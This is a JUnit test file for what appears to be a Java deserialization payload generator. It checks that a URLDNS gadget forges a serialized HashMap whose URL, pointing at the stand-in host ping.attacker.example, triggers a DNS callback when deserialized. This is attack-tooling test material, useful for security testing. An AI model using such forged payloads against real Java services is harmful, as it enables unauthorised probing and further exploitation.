package labs.fecai.deserf.gadgets;

import labs.fecai.deserf.core.ProbeCountingFactory;
import labs.fecai.deserf.core.StreamHeader;
import org.junit.jupiter.api.BeforeAll;
import org.junit.jupiter.api.Test;

import java.io.ByteArrayInputStream;
import java.io.ObjectInputStream;
import java.lang.reflect.Field;
import java.net.URL;
import java.util.HashMap;
import java.util.Map;

import static org.junit.jupiter.api.Assertions.assertArrayEquals;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;

class UrlDnsForgeTest {

    private static final String SPEC = "http://ping.attacker.example/token";

    @BeforeAll
    static void installSilentFactory() {
        ProbeCountingFactory.installOnce();
    }

    private static Map<String, String> options(String spec) {
        Map<String, String> options = new HashMap<>();
        options.put(UrlDnsGadget.OPTION_URL, spec);
        return options;
    }

    @Test
    void forgeProducesStreamHeaderBytes() {
        byte[] bytes = new UrlDnsGadget().forge(options(SPEC));
        assertTrue(StreamHeader.matches(bytes));
        assertEquals("ac ed 00 05", StreamHeader.inspect(bytes).actual());
    }

    @Test
    void roundTripReadsSingleUrlEntry() throws Exception {
        byte[] bytes = new UrlDnsGadget().forge(options(SPEC));

        Object restored;
        try (ObjectInputStream stream = new ObjectInputStream(new ByteArrayInputStream(bytes))) {
            restored = stream.readObject();
        }

        @SuppressWarnings("unchecked")
        HashMap<URL, String> map = (HashMap<URL, String>) restored;
        assertEquals(1, map.size());
        assertEquals("deserf", map.values().iterator().next());
        URL key = map.keySet().iterator().next();
        assertEquals("http", key.getProtocol());
        assertEquals("ping.attacker.example", key.getHost());
        assertEquals("/token", key.getPath());
    }

    @Test
    void forgeIsDeterministic() {
        byte[] first = new UrlDnsGadget().forge(options(SPEC));
        byte[] second = new UrlDnsGadget().forge(options(SPEC));
        assertArrayEquals(first, second);
    }

    @Test
    void forgedUrlDefersHashComputation() {
        UrlDnsGadget gadget = new UrlDnsGadget();
        @SuppressWarnings("unchecked")
        Map<URL, String> graph = (Map<URL, String>) gadget.graph(options(SPEC));
        URL url = graph.keySet().iterator().next();
        assertEquals(-1, deferredHash(url));
    }

    @Test
    void rejectsMissingUrlOption() {
        assertThrows(IllegalArgumentException.class, () -> new UrlDnsGadget().forge(Map.of()));
    }

    @Test
    void rejectsBlankUrlOption() {
        assertThrows(IllegalArgumentException.class, () -> new UrlDnsGadget().forge(options("   ")));
    }

    @Test
    void rejectsUrlWithoutHost() {
        assertThrows(IllegalArgumentException.class,
                () -> new UrlDnsGadget().forge(options("http:///nohost")));
    }

    @Test
    void rejectsMalformedUrl() {
        assertThrows(IllegalArgumentException.class,
                () -> new UrlDnsGadget().forge(options("ht tp://broken.example/x")));
    }

    @Test
    void rejectsNonHttpScheme() {
        assertThrows(IllegalArgumentException.class,
                () -> new UrlDnsGadget().forge(options("ftp://host.example/file")));
    }

    @Test
    void registryListsUrldns() {
        GadgetRegistry registry = GadgetRegistry.defaultRegistry();
        assertTrue(registry.names().contains("urldns"));
        assertTrue(registry.find("urldns").isPresent());
        assertTrue(registry.find("nope").isEmpty());
        registry.all().forEach(gadget -> assertTrue(gadget.summary() != null && !gadget.summary().isBlank()));
    }

    private static int deferredHash(URL url) {
        try {
            Field field = URL.class.getDeclaredField("hashCode");
            field.setAccessible(true);
            return field.getInt(url);
        } catch (ReflectiveOperationException denied) {
            throw new IllegalStateException(denied);
        }
    }
}
